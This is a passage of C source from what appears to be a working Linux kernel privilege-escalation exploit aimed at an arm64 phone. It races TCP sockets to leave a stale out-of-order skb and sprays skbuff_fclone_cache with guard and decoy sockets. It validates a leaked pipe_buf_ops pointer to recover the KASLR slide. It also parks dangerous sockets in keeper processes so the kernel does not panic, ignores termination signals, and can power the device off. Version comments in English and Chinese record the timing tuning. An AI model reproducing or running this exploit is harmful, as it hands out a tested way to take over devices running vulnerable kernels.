		 * means this slot's groomed state cannot pass the gate at
		 * all; sweep/delay changes will not help.  Give up on the
		 * slot early instead of burning all 32 attempts. */
		if (!usable_gate &&
		    (!q_lane.peer_inflight_sampled ||
		     !q_lane.peer_inflight_at_v)) {
			gate_dead_streak++;
			if (gate_abort_limit != 0 &&
			    gate_dead_streak >= gate_abort_limit)
				gate_abort_now = true;
		} else {
			gate_dead_streak = 0;
		}
		RACE_VERBOSE_LOG(
			"RACEGATE a=%u ooo=%u vd=%d ps=%d pi=%d conn=%d lbv=%d qe=%d ve=%d\n",
			attempt, victim_ooo, q_lane.v_done ? 1 : 0,
			q_lane.peer_inflight_sampled ? 1 : 0,
			q_lane.peer_inflight_at_v ? 1 : 0,
			connected ? 1 : 0, q_lane.l_before_v ? 1 : 0,
			q_lane.final_error, v_lane.final_error);
		RACE_VERBOSE_LOG(
			"RACETIME a=%u old_start=%llu old_end=%llu old_ns=%llu morph=%llu v_send=%llu v_from_start=%llu\n",
			attempt,
			(unsigned long long)old.send_start_ns,
			(unsigned long long)old.send_end_ns,
			(unsigned long long)(old.send_end_ns >=
				old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0),
			(unsigned long long)morph_ns,
			(unsigned long long)q_lane.v_send_ns,
			(unsigned long long)(q_lane.v_send_ns >=
				q_lane.start_ns ?
				q_lane.v_send_ns - q_lane.start_ns : 0));
		RACE_VERBOSE_LOG(
			"RACELANE a=%u q_start=%llu q_conn_start=%llu q_conn_ret=%llu q_connected=%llu q_early_l=%zd q_early_v=%zd q_late_l=%zd q_late_v=%zd v_start=%llu v_conn_start=%llu v_conn_ret=%llu v_connected=%llu\n",
			attempt,
			(unsigned long long)q_lane.start_ns,
			(unsigned long long)q_lane.connect_start_ns,
			(unsigned long long)q_lane.connect_return_ns,
			(unsigned long long)q_lane.connected_ns,
			q_lane.early_l, q_lane.early_v,
			q_lane.late_l, q_lane.late_v,
			(unsigned long long)v_lane.start_ns,
			(unsigned long long)v_lane.connect_start_ns,
			(unsigned long long)v_lane.connect_return_ns,
			(unsigned long long)v_lane.connected_ns);
		if (usable_gate) {
			int shield_error = set_integer_option(
				victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);

			if (shield_error != 0) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine(
					"IPv6 reset shield failed after candidate gate",
					false);
			}
			if (!distinct_wait_nonzero(
					&old.done,
					deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
			    atomic_load_explicit(&old.error,
						 memory_order_acquire) != 0) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine(
					"old child-purge completion failed", false);
			}
#ifdef PHONE_CHILD_OLD
#ifndef PHONE_OLD_HOLD
			if (old_pid > 0) {
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
			RACE_VERBOSE_LOG(
				"RACEDONE a=%u old_ns=%llu old_end=%llu v_send=%llu q_connected=%llu v_connected=%llu\n",
				attempt,
				(unsigned long long)(old.send_end_ns >= old.send_start_ns ?
					old.send_end_ns - old.send_start_ns : 0),
				(unsigned long long)old.send_end_ns,
				(unsigned long long)q_lane.v_send_ns,
				(unsigned long long)q_lane.connected_ns,
				(unsigned long long)v_lane.connected_ns);
			post_info_error = read_ooo_packets(victim_fd,
							   &victim_ooo_after);
			rmem_error = read_socket_meminfo(victim_fd, &victim_rmem,
							 &victim_backlog);
		}
		if (usable_gate && post_info_error == 0 && rmem_error == 0 &&
		    (victim_rmem != 0U || victim_backlog != 0U)) {
			const char *rpe = getenv("ROOT_POLL_MS");
			/* 1.91: 默认 50ms 太长——1.90 日志里 held 尝试的
			 * held_us 恰好是 50380/50054，即整段 50ms 都在轮询
			 * rmem 归零。1.98 降到 12ms。
			 * 2.0: 12 → 6ms。1.98 那次命中的 attempt 这段轮询
			 * 只花 143/1257/1290us（win 的 held_us），12ms 只是
			 * 在给失败的 root_rmem attempt 烧时间。6ms 是命中值
			 * 的 4.5 倍余量。
			 * （1.99 试过 4ms，同版本还改了别的 → 那一版 Stage C
			 * slot 11 FWD1 panic，原因归到并发的 dispose 线程上了，
			 * 保守起见 2.0 用 6ms。） */
			unsigned long poll_ms = rpe != NULL && rpe[0] != '\0' ?
				strtoul(rpe, NULL, 0) : 6UL;
			uint64_t poll_end;
			uint64_t poll_start;

			if (poll_ms == 0UL)
				poll_ms = 1UL;
			if (poll_ms > 500UL)
				poll_ms = 500UL;
			poll_end = monotonic_ns() +
				(uint64_t)poll_ms * UINT64_C(1000000);
			poll_start = monotonic_ns();
			while (monotonic_ns() < poll_end && interrupted == 0) {
				unsigned int pr = 0, pb = 0;
				cpu_relax_local();
				if (read_socket_meminfo(victim_fd, &pr, &pb) != 0)
					break;
				if (pr == 0U && pb == 0U) {
					victim_rmem = pr;
					victim_backlog = pb;
					break;
				}
			}
			RACE_VERBOSE_LOG("RACEPOLL a=%u waited_us=%llu rmem=%u bl=%u\n",
				attempt,
				(unsigned long long)((monotonic_ns() - poll_start) / 1000U),
				victim_rmem, victim_backlog);
		}
		at_held = monotonic_ns();
		at_stage = "held";
		{
			int oerr = -1; socklen_t olen = sizeof(oerr);
			struct tcp_info oi; socklen_t oisz = sizeof(oi);
			unsigned int ost = 999;
#ifdef PHONE_CHILD_OLD
			int ofd = -1;
#else
			int ofd = old.fd;
#endif
			if (ofd >= 0) {
				memset(&oi, 0, sizeof(oi));
				(void)getsockopt(ofd, SOL_SOCKET, SO_ERROR, &oerr, &olen);
				(void)getsockopt(ofd, IPPROTO_TCP, TCP_INFO, &oi, &oisz);
				ost = oi.tcpi_state;
			}
			RACE_VERBOSE_LOG("RACEOLD a=%u state=%u err=%d old_err=%d ooo_after=%u\n",
				attempt, ost, oerr,
				atomic_load_explicit(&old.error, memory_order_acquire),
				victim_ooo_after);
		}
		root_gate = usable_gate && post_info_error == 0 &&
			victim_ooo_after != 0U && rmem_error == 0 &&
			victim_rmem == 0U && victim_backlog == 0U;
		if (usable_gate && !root_gate) {
			if (post_info_error != 0 || rmem_error != 0)
				usable_root_info++;
			else if (victim_ooo_after == 0U)
				usable_root_ooo0++;
			else
				usable_root_rmem++;
		}
		RACE_VERBOSE_LOG(
			"RACEPOST a=%u pooo=%u rmem=%u bl=%u pie=%d rme=%d root=%d mb=%lu mp=%lu mbr=%d mbe=%d\n",
			attempt, victim_ooo_after, victim_rmem,
			victim_backlog, post_info_error, rmem_error,
			root_gate ? 1 : 0,
			(unsigned long)atomic_load_explicit(&old.mb_count,
							    memory_order_relaxed),
			(unsigned long)atomic_load_explicit(&old.mp_count,
							    memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_ready,
					     memory_order_relaxed),
			atomic_load_explicit(&old.mb_helper_error,
					     memory_order_relaxed));
		{
			/* A held attempt that failed only at the root gate
			 * (ooo/rmem/info) means the storm landed too early
			 * relative to v: pull send_before back toward base. */
			bool cand_gate = usable_gate;

			usable_gate = root_gate;
			if (!usable_gate && cand_gate && last_held) {
				g_storm_sb_bias_ns += 10000;
				if (g_storm_sb_bias_ns > 0)
					g_storm_sb_bias_ns = 0;
			}
		}
		if (!usable_gate) {
			goto safe_round_done;
		}

		ATTIME_EMIT("win");
		fprintf(stderr,
			"RACE_WIN a=%u ooo=%u old_ns=%llu morph_to_v_us=%llu q_conn_us=%llu\n",
			attempt, victim_ooo_after,
			(unsigned long long)(old.send_end_ns >=
				old.send_start_ns ?
				old.send_end_ns - old.send_start_ns : 0),
			(unsigned long long)(q_lane.v_send_ns >= morph_ns ?
				(q_lane.v_send_ns - morph_ns) / 1000U : 0),
			(unsigned long long)(q_lane.connect_return_ns >=
				q_lane.connect_start_ns ?
				(q_lane.connect_return_ns -
				 q_lane.connect_start_ns) / 1000U : 0));
		result->hazardous = true;
		result->victim_fd = victim_fd;
		result->q_fd = q_fd;
		/* Park a duplicate of the hazardous victim socket in the
		 * keeper process.  If the exploit is later SIGKILLed, its
		 * fd-table teardown then only drops the parent's reference
		 * and never runs __tcp_close() on a socket whose OOO tree
		 * (or receive queue) still points at a stale skb. */
		keeper_hold_fd(victim_fd);
#ifdef PHONE_CHILD_OLD
		result->old_fd = -1;
#else
		result->old_fd = old.fd;
#endif
		result->attempt = attempt;
		result->victim_ooo = victim_ooo;
		fprintf(stderr,
			"RACE_SUMMARY attempts=%u root=1 pi_miss=%u (unsampled=%u late=%u ev=%d/%d lv=%d/%d) ooo_miss=%u gate_miss=%u root_ooo0=%u root_rmem=%u root_info=%u limit=%u streak=%u storm_bad=%u held=%u short=%u sbb=%d\n",
			attempts_done, pi_miss, pi_unsampled, pi_late,
			last_early_v, last_ve_errno, last_late_v, last_vl_errno,
			ooo_miss, gate_miss,
			usable_root_ooo0, usable_root_rmem, usable_root_info,
			gate_abort_limit, gate_dead_streak,
			g_storm_timing_fail, g_attempt_old_held,
			g_attempt_old_short, g_storm_sb_bias_ns);
		return 0;

safe_round_done:
		if (v_started && !v_joined) {
			atomic_store_explicit(&v_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&v_lane.go, 1, memory_order_release);
			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
#ifdef PHONE_CHILD_OLD
#ifdef PHONE_OLD_HOLD
			atomic_store_explicit(&old.mb_stop, 1,
					      memory_order_release);
#else
			if (old_pid > 0) {
				(void)kill(old_pid, SIGKILL);
				(void)waitpid(old_pid, NULL, 0);
				old_pid = -1;
			}
#endif
#else
			(void)pthread_join(old_thread_id, NULL);
#endif
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS) {
				keeper_hold_fd(victim_fd);
				keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
				keeper_hold_fd(old.fd);
#endif
				distinct_quarantine("retained-round array exhausted",
						    false);
			}
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
#ifdef PHONE_CHILD_OLD
			result->held[held].old_fd = -1;
#else
			result->held[held].old_fd = old.fd;
#endif
			/* These morphed sockets are abandoned on purpose:
			 * closing one with a dangling race tree would purge it
			 * and panic.  Hand duplicates to the keeper so process
			 * exit/kill cannot drop the last reference. */
			keeper_hold_fd(victim_fd);
			keeper_hold_fd(q_fd);
#ifndef PHONE_CHILD_OLD
			keeper_hold_fd(old.fd);
#endif
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			ATTIME_EMIT(at_stage);
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
#ifndef PHONE_CHILD_OLD
		if (old_started && old.fd >= 0)
			close(old.fd);
#endif
		ATTIME_EMIT(at_stage);
		if (gate_abort_now) {
			fprintf(stderr,
				"RACE_ABORT_GATE attempts=%u pi_miss=%u (unsampled=%u late=%u) ooo_miss=%u\n",
				attempts_done, pi_miss, pi_unsampled, pi_late,
				ooo_miss);
			break;
		}
	}
	fprintf(stderr,
		"RACE_SUMMARY attempts=%u root=0 pi_miss=%u (unsampled=%u late=%u ev=%d/%d lv=%d/%d) ooo_miss=%u gate_miss=%u root_ooo0=%u root_rmem=%u root_info=%u limit=%u streak=%u storm_bad=%u held=%u short=%u sbb=%d\n",
		attempts_done, pi_miss, pi_unsampled, pi_late,
		last_early_v, last_ve_errno, last_late_v, last_vl_errno,
		ooo_miss, gate_miss,
		usable_root_ooo0, usable_root_rmem, usable_root_info,
		gate_abort_limit, gate_dead_streak,
		g_storm_timing_fail, g_attempt_old_held,
		g_attempt_old_short, g_storm_sb_bias_ns);
	return stopping() ? ETIMEDOUT : EAGAIN;
}

#undef old

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t ops_base = g_prof.leak_use_vmsplice ?
		g_prof.sym_user_page_pipe_buf_ops :
		g_prof.sym_anon_pipe_buf_ops;
	uint64_t displacement;

	if (ops_base == 0 || leaked_ops < ops_base)
		return false;
	displacement = leaked_ops - ops_base;
	if (displacement < g_prof.slide_min ||
	    displacement >= g_prof.slide_max ||
	    (displacement & (g_prof.slide_align - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

/* Once hazardous descriptors are parked there is no safe exit path: an
 * uncaught termination signal drops our references (and, if the whole app
 * cgroup is killed, the keepers' references too), letting __tcp_close()
 * walk dangling OOO/receive-queue state.  Ignore every catchable signal
 * before parking; only SIGKILL/reboot can end the process. */
static void park_ignore_catchable_signals(void)
{
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	(void)signal(SIGQUIT, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGALRM, SIG_IGN);
	(void)signal(SIGUSR1, SIG_IGN);
	(void)signal(SIGUSR2, SIG_IGN);
	(void)signal(SIGPIPE, SIG_IGN);
	(void)signal(SIGXCPU, SIG_IGN);
	(void)signal(SIGXFSZ, SIG_IGN);
}

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	park_ignore_catchable_signals();
	fprintf(success ? stdout : stderr,
		"QUARANTINE success=%u reason=%s; hazardous descriptors retained\n",
		success ? 1U : 0U, reason);
	fflush(stdout);
	fflush(stderr);
#ifndef PHONE_SAFE
	sync();
	reboot(RB_POWER_OFF);
#endif
	/* Automatic fail-safe stop: once every still-open socket in this
	 * process has been handed to the detached keepers, exiting main
	 * cannot run a destructor for a hazardous socket, and the App route
	 * observes a non-zero exit instead of waiting for its timeout.  If
	 * any handoff failed (or keepers are unavailable), keep the process
	 * parked so no fd is dropped locally. */
	if (!success && keeper_available()) {
		release_safe_pools();
		if (keeper_hold_all_sockets() == 0 &&
		    g_keeper_hold_failures == 0U) {
			fprintf(stderr, "FAILSTOP reason=%s rc=3\n", reason);
			fflush(stdout);
			fflush(stderr);
			_exit(3);
		}
		fprintf(stderr,
			"FAILSTOP_UNAVAILABLE reason=%s hold_failures=%u; parking\n",
			reason, g_keeper_hold_failures);
		fflush(stderr);
	}
	for (;;)
		pause();
}


#define FULL_LEAK_MAX_STAGES 16U
#define FULL_FINAL_MAX_STAGES 24U
#define FULL_GATE_ATTEMPTS_PER_STAGE 4U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
/* Clean-fill guards armed on q_cpu immediately before the race.  The
 * skbuff_fclone_cache is shared with every TCP skb on the device, and
 * quarantined failed rounds retain live V/L skbs in some of its partial
 * slabs.  Allocating well over the cache's free-object count on q_cpu right
 * before each race attempt guarantees the active slab at race time is
 * a fresh slab containing only our guard skbs, not a leftover partial
 * slab poisoned by retained skbs from earlier attempts.  Those guards
 * are drained before Q is closed, so the stale node's slab becomes
 * fully owned by post-gate guards and can be discarded to buddy. */
#define FULL_FLUSH_GUARD_COUNT 512U
#define FULL_FLUSH_GUARD_MAX   32768U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS (((FULL_FLUSH_GUARD_MAX > FULL_GUARD_COUNT ? \
	FULL_FLUSH_GUARD_MAX : FULL_GUARD_COUNT) + 63U) / 64U)
#ifndef FULL_LEAK_LOST_SIZE
#define FULL_LEAK_LOST_SIZE 80U
#endif
#ifndef FULL_LEAK_AUX_B_SIZE
#define FULL_LEAK_AUX_B_SIZE OOO_LEN
#endif
#define FULL_LEAK_PIPE_COUNT 256U
#define FULL_LEAK_PIPE_SIZE 262144U
#define FULL_LEAK_PIPE_SHRINK_SIZE 4096U
#define FULL_LEAK_MIN_RESIZED_PIPES 16U
#define FULL_LEAK_RETIRED_PIPE_SIZE 16384

/* 6.18.21 (arm64): calibrated working delay is 300 us; env DELAY_US
 * overrides every stage for on-device tuning. */
static unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	50U, 75U, 100U, 125U, 150U, 175U, 200U, 250U,
	300U, 150U, 100U, 200U, 300U, 250U, 125U, 75U
};


#define DECOY_MAX_PAIRS 8192U
#define DECOY_MAX_CPUS 16U
/* The guard-drain phase can leave thousands of free objects in
 * skbuff_fclone_cache spread over the per-CPU caches/partial lists,
 * especially after several failed race attempts kept hazardous sockets
 * alive in slabs of their own.  Allocate enough valid one-node OOO decoy
 * skbs to consume all of them: if the kmalloc-512 spray (or the Stage A B
 * send) missed the stale fclone slot, a decoy B skb_s2 then occupies it as
 * a valid one-node rbtree root instead of a freed SLUB object whose
 * rbnode.parent_color holds the coded freelist pointer.
 *
 * Allocation notes (validated with tmp/probe_decoy_v7.c):
 *  - A zero-window design that queued L during prepare and B at fire
 *    time coalesces B into the already-queued L skb; the split then
 *    happens on the CPU that opens the window, and draining dummy fill
 *    bytes frees fclone objects into that CPU's freelist first, so the
 *    decoy allocations only recycle those objects and never reach the
 *    stale slot.  Instead decoy pairs stay idle (window fully open) and
 *    decoy_fire sends L then B on the target CPU: the L skb is allocated
 *    on that CPU, TCP splits/delivers there, and B arrives as an OOO
 *    node carried by an fclone object allocated on the same CPU.
 *  - An out-of-order L/B split needs L to be a whole multiple of the
 *    sender MSS so that the B segment is not merged into an L segment
 *    (which the socket filter would drop).  The listener advertises a
 *    small MSS (TCP_MAXSEG) so several L segments plus B still fit in
 *    the initial congestion window: each segment's L skb (and the split
 *    fragments) allocates fresh fclone objects on the pinned CPU.
 *  - decoy_fire_b concentrates most B allocations on the stale object's
 *    CPU (q_cpu).  Spreading 1536 allocations as 192/CPU did not cover
 *    the per-CPU partial lists left behind by failed attempts, and a
 *    stale slot in a still-cached partial slab then panicked in rb_next.
 *  - Decoy sockets bind their local ports from a dedicated range
 *    (10000..19999) instead of ephemeral ports (32768..60999): race
 *    victim/q ports with PORT_SHIFT >= 9000 live in the ephemeral range,
 *    so decoy sockets used to collide with race port binds, and a shared
 *    listener keeps total port usage at count+1. */
#define DECOY_PER_CPU_DEFAULT 192U
#define DECOY_PAIRS_DEFAULT 1024U
#define DECOY_PORT_BASE 4000U
#define DECOY_PORT_END 19999U
#define DECOY_RCVBUF 2048
#define DECOY_MSS 512
#define DECOY_MAX_SEGMENTS 9U

static cpu_set_t g_decoy_allowed_cpus;
static bool g_decoy_allowed_cpus_valid;

static bool decoy_enabled(void)
{
	const char *e = getenv("DECOY");

	return e == NULL || e[0] == '\0' || atoi(e) != 0;
}

/* Decoy receivers only need to drop the gap-creating 'L' segment and
 * accept the trailing 'B' segment.  The race's 4000-insn hot filter is
 * not needed here and would only slow the decoy phases down.  Socket
 * filters see skb->data at the TCP header; offset 40 is inside the
 * payload for both L (single MSS) and B (64 bytes) since the TCP header
 * is at most 32 bytes with timestamps. */
static int decoy_attach_drop_l(int descriptor)
{
	struct sock_filter insns[] = {
		BPF_STMT(BPF_LD | BPF_B | BPF_ABS, 40),
		BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, 'L', 0, 1),
		BPF_STMT(BPF_RET | BPF_K, 0),
		BPF_STMT(BPF_RET | BPF_K, 0xffffffff),
	};
	struct sock_fprog program = {
		.len = (unsigned short)(sizeof(insns) / sizeof(insns[0])),
		.filter = insns,
	};

	return setsockopt(descriptor, SOL_SOCKET, SO_ATTACH_FILTER,
			  &program, sizeof(program));
}

static void decoy_capture_allowed_cpus(void)
{
	CPU_ZERO(&g_decoy_allowed_cpus);
	g_decoy_allowed_cpus_valid =
		sched_getaffinity(0, sizeof(g_decoy_allowed_cpus),
				  &g_decoy_allowed_cpus) == 0;
}

/* Return the process-wide allowed CPU list minus @avoid_cpu.  Callers
 * are frequently pinned to q_cpu while spawning parallel helper threads;
 * sched_getaffinity(0) on such a thread returns only q_cpu, which made
 * every worker inherit the pinned mask and silently serialized pair
 * creation on the race CPU.  Use the startup snapshot instead. */
static unsigned int proc_allowed_cpus(int *out, unsigned int cap,
				      int avoid_cpu)
{
	cpu_set_t mask;
	unsigned int n = 0;
	int i;

	CPU_ZERO(&mask);
	if (g_decoy_allowed_cpus_valid) {
		mask = g_decoy_allowed_cpus;
	} else if (sched_getaffinity(0, sizeof(mask), &mask) != 0) {
		return 0;
	}
	for (i = 0; i < CPU_SETSIZE && n < cap; i++) {
		if (CPU_ISSET(i, &mask) && i != avoid_cpu)
			out[n++] = i;
	}
	if (n == 0) {
		for (i = 0; i < CPU_SETSIZE && n < cap; i++) {
			if (CPU_ISSET(i, &mask))
				out[n++] = i;
		}
	}
	return n;
}

/* 2.0: 这里不再单开并行 close —— 上面的注释（g_stage_cleanup_cpu）说了，
 * 大量 fclone/socket 的释放只能落在那一个「非 reclaim」CPU 上，散到
 * v/morph/old/q 会把下一 stage 的 order-2 PCP 回收搅乱；TD_CLOSE_THREADS
 * 也回到 4。1.99 把 dispose 线程加到 8 时，第 8 个线程（cpu=-1 不绑核）
 * 会落在主线程的 q_cpu 上，就是那边 Stage C slot 11 FWD1 panic 的头号嫌疑。 */

struct decoy_set {
	unsigned int count;
	unsigned int sent;
	unsigned int ooo;
	unsigned int err_pairs;
	unsigned int incomplete_count;
	unsigned int per_cpu;
	unsigned int l_len;
	unsigned int mss;
	int ncpu;
	int cpus[DECOY_MAX_CPUS];
	bool incomplete;
	unsigned char *failed;
	struct pair *pairs;
	unsigned int *llens;
	unsigned int *wnds;
};

static void decoy_init(struct decoy_set *d)
{
	memset(d, 0, sizeof(*d));
}

static unsigned int decoy_init_cpus(struct decoy_set *d)
{
	int c;

	d->ncpu = 0;
	if (g_decoy_allowed_cpus_valid) {
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &g_decoy_allowed_cpus))
				d->cpus[d->ncpu++] = c;
		}
	}
	if (d->ncpu == 0) {
		cpu_set_t allowed;

		CPU_ZERO(&allowed);
		if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
			for (c = 0; c < 8 &&
				    d->ncpu < (int)DECOY_MAX_CPUS; c++)
				d->cpus[d->ncpu++] = c;
			return (unsigned int)d->ncpu;
		}
		for (c = 0; c < CPU_SETSIZE &&
			    d->ncpu < (int)DECOY_MAX_CPUS; c++) {
			if (CPU_ISSET(c, &allowed))
				d->cpus[d->ncpu++] = c;
		}
	}
	return (unsigned int)d->ncpu;
}

static int decoy_pick_cpu(int old_cpu, int morph_cpu, int v_cpu, int q_cpu)
{
	int c;

	for (c = 0; c < 8; c++) {
		cpu_set_t set;

		if (c == old_cpu || c == morph_cpu || c == v_cpu || c == q_cpu)
			continue;
		CPU_ZERO(&set);
		CPU_SET(c, &set);
		if (sched_setaffinity(0, sizeof(set), &set) == 0)
			return c;
	}
	return q_cpu;
}

/* Decoy sockets bind local ports from a dedicated non-ephemeral range so
 * they never collide with race ports (20000+PORT_SHIFT, which overlap the
 * kernel ephemeral range 32768..60999 when PORT_SHIFT >= 9000). */
struct decoy_port_cursor {
	atomic_uint next;
	uint32_t addr;
};

static atomic_uint g_decoy_alias_seq;

static uint32_t decoy_alias_addr(unsigned int alias_seq)
{
	unsigned int seed =
		((unsigned int)getpid() * 1103515245U) ^
		(unsigned int)(monotonic_ns() >> 20) ^
		(alias_seq * 2654435761U);

	return htonl(0x7f000000U | (2U + (seed % 249U)));
}

static int decoy_bind_port(int fd, struct decoy_port_cursor *cursor,
			   uint16_t *port_out)
{
	struct sockaddr_in local;
	unsigned int tries = DECOY_PORT_END - DECOY_PORT_BASE + 1U;

	{
		const unsigned int span = DECOY_PORT_END - DECOY_PORT_BASE + 1U;

		while (tries--) {
			unsigned int raw = atomic_fetch_add_explicit(
				&cursor->next, 1U, memory_order_relaxed);
			uint16_t port = (uint16_t)(DECOY_PORT_BASE +
				((raw - DECOY_PORT_BASE) % span));

			memset(&local, 0, sizeof(local));
			local.sin_family = AF_INET;
			local.sin_addr.s_addr = cursor->addr;
			local.sin_port = htons(port);
			if (bind(fd, (struct sockaddr *)&local,
				 sizeof(local)) == 0) {
				*port_out = port;
				return 0;
			}
			if (errno != EADDRINUSE && errno != EACCES &&
			    errno != EPERM)
				return -errno;
		}
	}
	return -EADDRINUSE;
}

/* One shared listener carries every decoy connection: each pair only
 * consumes one sender-side port from the dedicated range, so a 6144-pair
 * pool needs 6145 ports instead of 12288 and does not exhaust the
 * ephemeral range across retries. */
static int decoy_open_listener(struct sockaddr_in *address_out,
			       struct decoy_port_cursor *cursor)
{
	struct sockaddr_in address;
	socklen_t address_length = sizeof(address);
	uint16_t port;
	int listener;
	int error_number = 0;
	int rcvbuf = DECOY_RCVBUF;

	listener = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (listener < 0)
		return -errno;
	if (set_integer_option(listener, SOL_SOCKET, SO_REUSEADDR, 1) != 0 ||
	    set_integer_option(listener, SOL_SOCKET, SO_RCVBUF, rcvbuf) != 0 ||
	    set_integer_option(listener, IPPROTO_TCP, TCP_MAXSEG,
			       DECOY_MSS) != 0) {
		error_number = errno;
		goto failure;
	}
	error_number = decoy_bind_port(listener, cursor, &port);
	if (error_number != 0)
		goto failure;
	if (listen(listener, 128) != 0 ||
	    getsockname(listener, (struct sockaddr *)&address,
			&address_length) != 0) {
		error_number = errno;
		goto failure;
	}
	address.sin_family = AF_INET;
	address.sin_addr.s_addr = cursor->addr;
	*address_out = address;
	return listener;

failure:
	close(listener);
	return error_number != 0 ? error_number : EINVAL;
}

/* Establish one idle decoy connection on the shared listener with a small
 * MSS and attach the drop-L filter.  Compute the per-pair L length so
 * that L consists of whole MSS-sized segments and B stays a separate final
 * segment within both the peer receive window and the sender's initial
 * congestion window. */
static int decoy_make_pair(const struct sock_filter *filter,
			   int listener, const struct sockaddr_in *address,
			   struct decoy_port_cursor *cursor,
			   struct pair *pair, unsigned int *l_len_out,
			   unsigned int *mss_out, unsigned int *wnd_out)
{
	struct tcp_info info;
	socklen_t info_size = sizeof(info);
	uint16_t local_port;
	int accepted;
	int error_number = 0;
	unsigned int max_win_seg, max_cwnd_seg, nseg;

	(void)filter;
	pair->tx = -1;
	pair->rx = -1;
	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC,
			  0);
	if (pair->tx < 0)
		return -errno;
	if (set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	error_number = decoy_bind_port(pair->tx, cursor, &local_port);
	if (error_number != 0)
		goto failure_pair;
	error_number = connect_until(pair->tx,
				     (const struct sockaddr *)address,
				     sizeof(*address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure_pair;
	accepted = accept_until(listener, deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (accepted < 0) {
		error_number = -accepted;
		goto failure_pair;
	}
	pair->rx = accepted;
	if (set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	error_number = decoy_attach_drop_l(pair->rx);
	if (error_number != 0)
		goto failure_pair;
	memset(&info, 0, sizeof(info));
	if (getsockopt(pair->tx, IPPROTO_TCP, TCP_INFO, &info,
		       &info_size) != 0) {
		error_number = errno;
		goto failure_pair;
	}
	if (info.tcpi_snd_mss < 128U || info.tcpi_snd_mss > 2040U ||
	    info.tcpi_snd_wnd < info.tcpi_snd_mss + OOO_LEN ||
	    info.tcpi_snd_cwnd < 2U) {
		fprintf(stderr,
			"DECOY_PAIR_BAD_GEOM wnd=%u mss=%u cwnd=%u\n",
			info.tcpi_snd_wnd, info.tcpi_snd_mss,
			info.tcpi_snd_cwnd);
		error_number = EINVAL;
		goto failure_pair;
	}
	/* A single MSS-sized L segment creates the out-of-order gap for
	 * the following B segment; keeping L short keeps the L->B phase
	 * short and leaves the retransmit timer far from expiry. */
	max_win_seg = (info.tcpi_snd_wnd - OOO_LEN) / info.tcpi_snd_mss;
	max_cwnd_seg = (unsigned int)info.tcpi_snd_cwnd - 1U;
	nseg = max_win_seg < max_cwnd_seg ? max_win_seg : max_cwnd_seg;
	if (nseg > 1U)
		nseg = 1U;
	if (nseg == 0U) {
		error_number = EINVAL;
		goto failure_pair;
	}
	*l_len_out = nseg * info.tcpi_snd_mss;
	if (mss_out != NULL)
		*mss_out = info.tcpi_snd_mss;
	if (wnd_out != NULL)
		*wnd_out = info.tcpi_snd_wnd;
	return 0;

failure_pair:
	if (pair->rx >= 0)
		close(pair->rx);
	if (pair->tx >= 0)
		close(pair->tx);
	pair->rx = -1;
	pair->tx = -1;
	return error_number != 0 ? error_number : EINVAL;
}

static void decoy_free_arrays(struct decoy_set *d)
{
	free(d->pairs);
	free(d->failed);
	free(d->llens);
	free(d->wnds);
	d->pairs = NULL;
	d->failed = NULL;
	d->llens = NULL;
	d->wnds = NULL;
}

#define DECOY_PREPARE_THREADS 16U

struct decoy_prepare_worker_ctx {
	struct decoy_set *d;
	const struct sock_filter *filter;
	struct decoy_port_cursor *cursor;
	unsigned int want;
